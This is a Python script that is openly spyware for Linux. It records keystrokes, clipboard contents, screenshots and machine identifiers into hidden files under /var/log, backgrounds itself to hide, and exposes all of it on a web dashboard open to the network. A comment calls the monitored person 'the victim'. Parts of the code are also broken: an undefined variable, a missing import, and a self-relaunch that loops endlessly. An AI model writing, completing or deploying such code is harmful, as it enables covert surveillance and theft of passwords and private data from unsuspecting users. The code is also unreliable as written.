#!/usr/bin/env python3
import os
import sys
import threading
import time
import pyperclip
from flask import Flask, render_template_string
import pynput.keyboard
from pynput.keyboard import Key, Listener
import pyautogui
from PIL import ImageGrab
import socket
import uuid
import psutil

# ===== [CONFIG] =====
LOG_FILE = "/var/log/system.logs"  # Hidden log file
SCREENSHOT_DIR = "/var/log/screenshots"  # Screenshot storage

# ===== [STEALTH MODE] =====
def hide_process():
    os.system(f"nohup {sys.argv[0]} > /dev/null 2>&1 &")
    sys.exit()

# ===== [KEYLOGGER CORE] =====
def on_press(key):
    try:
        with open(LOG_FILE, 'a') as f:
            if key == Key.space:
                f.write(' [SPACE] ')
            elif key == Key.enter:
                f.write(' [ENTER]\n')
            elif key == Key.backspace:
                f.write(' [BACKSPACE] ')
            elif key == Key.tab:
                f.write(' [TAB] ')
            elif key == Key.shift or key == Key.shift_r:
                f.write(' [SHIFT] ')
            elif key == Key.ctrl or key == Key.ctrl_r:
                f.write(' [CTRL] ')
            elif key == Key.esc:
                f.write(' [ESC] ')
            elif key == Key.delete:
                f.write(' [DEL] ')
            else:
                f.write(f'{key.char}')
    except:
        pass

# ===== [CLIPBOARD STEALER] =====
def steal_clipboard():
    while True:
        try:
            clipboard_data = pyperclip.paste()
            with open(LOG_FILE, 'a') as f:
                f.write(f"\n[CLIPBOARD]: {clipboard_data}\n")
        except:
            pass
        time.sleep(5)

# ===== [SCREENSHOT CAPTURE] =====
def capture_screenshot():
    os.makedirs(SCREENSHOT_DIR, exist_ok=True)
    while True:
        try:
            screenshot = ImageGrab.grab()
            screenshot.save(f"{SCREENSHOT_DIR}/screenshot_{int(time.time())}.png")
        except:
            pass
        time.sleep(30)

# ===== [SYSTEM INFO STEALER] =====
def steal_system_info():
    hostname = socket.gethostname()
    ip = socket.gethostbyname(hostname)
    mac = ':'.join(['{:02x}'.format((uuid.getnode() >> elements) & 0xff) for elements in range(0,2*6,2)][::-1])
    cpu = psutil.cpu_percent()
    ram = psutil.virtual_memory().percent
    with open(LOG_FILE, 'a') as f:
        f.write(f"\n[SYSTEM INFO]: Hostname: {hostname}, IP: {ip}, MAC: {mac}, CPU: {cpu}%, RAM: {ram}%\n")

# ===== [WEB DASHBOARD] =====
app = Flask(__name__)

HTML_TEMPLATE = """
<!DOCTYPE html>
<html>
<head>
    <title>🐧 Linux Keylogger Dashboard 🐧</title>
    <style>
        body { background: #121212; color: #00ff00; font-family: monospace; }
        .logs { white-space: pre; border: 1px solid #00ff00; padding: 10px; }
        .screenshot { margin: 10px; border: 1px solid #00ff00; }
    </style>
</head>
<body>
    <h1>👹 LINUX KEYLOGGER DASHBOARD 👹</h1>
    <h2>Hostname: {{ hostname }} | IP: {{ ip }} | MAC: {{ mac }}</h2>
    <h3>Keystrokes:</h3>
    <div class="logs">{{ logs }}</div>
    <h3>Screenshots:</h3>
    {% for screenshot in screenshots %}
        <img src="{{ screenshot }}" class="screenshot" width="300">
    {% endfor %}
    <script>setInterval(() => location.reload(), 2000);</script>
</body>
</html>
"""

@app.route('/')
def show_logs():
    try:
        with open(LOG_FILE, 'r') as f:
            logs = f.read()
    except:
        logs = "No logs yet... or the victim ain't typing shit 😈"

    screenshots = [f"/screenshots/{f}" for f in os.listdir(SCREENSHOT_DIR) if f.endswith('.png')]
    return render_template_string(HTML_TEMPLATE, logs=logs, hostname=socket.gethostname(), ip=socket.gethostbyname(socket.gethostname()), mac=mac, screenshots=screenshots)

@app.route('/screenshots/<filename>')
def get_screenshot(filename):
    return send_file(f"{SCREENSHOT_DIR}/{filename}")

# ===== [MAIN EXECUTION] =====
if __name__ == '__main__':
    # Hide process (stealth mode)
    hide_process()

    # Steal system info
    steal_system_info()

    # Start keylogger in background thread
    threading.Thread(target=lambda: Listener(on_press=on_press).start(), daemon=True).start()

    # Start clipboard stealer
    threading.Thread(target=steal_clipboard, daemon=True).start()

    # Start screenshot capture
    threading.Thread(target=capture_screenshot, daemon=True).start()

    # Start web server
    app.run(host='0.0.0.0', port=8080, debug=False)
